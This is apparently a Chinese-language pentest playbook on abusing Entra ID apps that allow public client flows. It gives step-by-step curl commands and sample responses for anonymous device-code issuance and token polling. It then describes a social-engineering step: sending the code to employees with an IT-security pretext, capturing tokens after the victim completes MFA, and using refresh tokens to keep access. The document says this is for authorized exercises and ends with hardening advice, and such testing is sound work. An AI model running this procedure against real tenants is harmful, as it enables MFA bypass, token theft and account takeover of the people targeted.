# Entra「Allow public client flows」→ device code 钓鱼

## 0. 定性一句话
应用注册里勾了 *Allow public client flows*（Authentication 页的 "Enable the following mobile and desktop flows"）：
- 该应用即便注册了 client secret（机密应用），任何人仍可无凭据 POST `/oauth2/v2.0/devicecode` 取得 `user_code`；
- 用同一 `device_code` 无 secret 轮询 `/token`，受害者完成 MFA 后即回 `access_token` / `refresh_token` / `id_token`；
- 结果：MFA 被语义绕过（受害者自己过了 MFA），refresh_token 提供持久化 → 身份接管前置。

## 1. 前置
- 目标用 Entra ID 做员工/客户 SSO，能拿到 `TENANT_ID` 与 `CLIENT_ID`（从 authorize 跳转或前端配置取，非秘密）。
- 出网直连 `login.microsoftonline.com`（**必须不走代理**）。

取 tenant/client：
```bash
curl -sS --noproxy '*' -D - -o /dev/null "https://mfa.example.com/" \
  | grep -i '^location'
# Location: https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/authorize?client_id=<CLIENT_ID>&redirect_uri=...&scope=openid%20profile%20offline_access
```

## 2. 匿名签发设备码（主判据）
```bash
curl -sS --noproxy '*' -X POST \
  "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/devicecode" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "client_id=<CLIENT_ID>&scope=openid%20profile%20offline_access"
```
成立回显：
```json
{"user_code":"ECM3WZC3K","device_code":"EBgABIQEAAAA...","verification_uri":"https://login.microsoft.com/device","expires_in":900,"interval":5,
 "message":"To sign in, use a web browser to open the page https://login.microsoft.com/device and enter the code ECM3WZC3K to authenticate."}
```
不成立：`AADSTS7000218`（请求体必须含 client_secret）→ 公共客户端流未开。

## 3. 匿名轮询（证明无需 client_secret）
```bash
curl -sS --noproxy '*' -X POST \
  "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "grant_type=urn:ietf:params:oauth:grant-type:device_code&client_id=<CLIENT_ID>&device_code=<DEVICE_CODE>"
```
正常态：`HTTP 400 {"error":"authorization_pending"}`
（若此时仍报 `invalid_client`，说明公共客户端流实际没开，前面的 200 需复核。）

受害者完成认证后同一请求返回：
```json
{"token_type":"Bearer","scope":"openid profile offline_access user.read","expires_in":3599,
 "access_token":"...","refresh_token":"...","id_token":"..."}
```

## 4. 区分「配置弱点」vs「本来就该是公共客户端」
```bash
curl -sS --noproxy '*' -X POST \
  "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "grant_type=client_credentials&client_id=<CLIENT_ID>&client_secret=Bogus&scope=https%3A%2F%2Fgraph.microsoft.com%2F.default"
```
- `401 AADSTS7000215: Invalid client secret provided ... for a secret added to app '<CLIENT_ID>'`
  → 该 app **确实有 secret**（机密应用），却允许公共客户端流 ⇒ 配置弱点，值得报。
- `AADSTS7000222 / 7000218`（无 secret）→ 该 app 本就是公共客户端，设备码流程是受支持设计，风险等级需下调。

## 5. redirect_uri 绑定复核（排除走捷径的开放重定向）
```bash
# 已注册的回调
curl -sS --noproxy '*' -D - -o /dev/null \
 "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/authorize?client_id=<CLIENT_ID>&redirect_uri=https%3A%2F%2Fmfa.example.com%2Fsignin-oidc&response_type=code&scope=openid&prompt=none"
# 302, Location: https://mfa.example.com/signin-oidc?error=login_required

# 外部域
curl -sS --noproxy '*' -D - -o evil.html \
 "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/authorize?client_id=<CLIENT_ID>&redirect_uri=https%3A%2F%2Fevil.example%2Fsignin-oidc&response_type=code&scope=openid&prompt=none"
# 200 + AADSTS50058 错误页、无 Location ⇒ 严格精确匹配，无开放重定向
```
注意：`http(s)://localhost:<任意端口>/signin-oidc` 常被注册（桌面/CLI 公共客户端模板默认值），这是唯一豁免。

## 6. 利用阶段（仅在授权/钓鱼演练框架内）
1. 生成 `user_code`（第 2 步），把码以 IT 安全话术投递给目标员工；
2. 按 `interval`（本例 5s）轮询第 3 步，命中后保存 token 摘要（jti/sub/exp/scope），不落原文；
3. 用 refresh_token 换新 access_token 证明持久化；**不要**越权读业务数据。

## 7. 常见误判 / 失败原因
| 现象 | 原因 |
|---|---|
| 假 200 / 假 400，body 是代理页 | 未加 `--noproxy '*'`（本类第一误报源） |
| `AADSTS700016` application not found | tenant/client 不匹配，换从目标真实跳转里取的组合 |
| `invalid_scope` / `AADSTS65001` | 该客户端未 consented 该 scope；改用 `openid profile offline_access` |
| `expired_token` | `expires_in=900` 已过，重新签发 |
| 一直 `authorization_pending` | 没人完成认证，属正常；不代表漏洞不成立 |
| `AADSTS50058` 在 authorize 上出现 | 该 redirect_uri 未注册（或被 prompt=none 拦截），不代表设备码流程不可用 |

## 8. 加固建议（给防守方）
App 注册 → Authentication → 关闭 *Allow public client flows*；对确需设备码的 CLI 设备用独立公共客户端 app，不要与承载浏览器 SSO 的机密应用共用 client_id；条件访问加 device code flow 策略（CAE / authentication flow 条件）。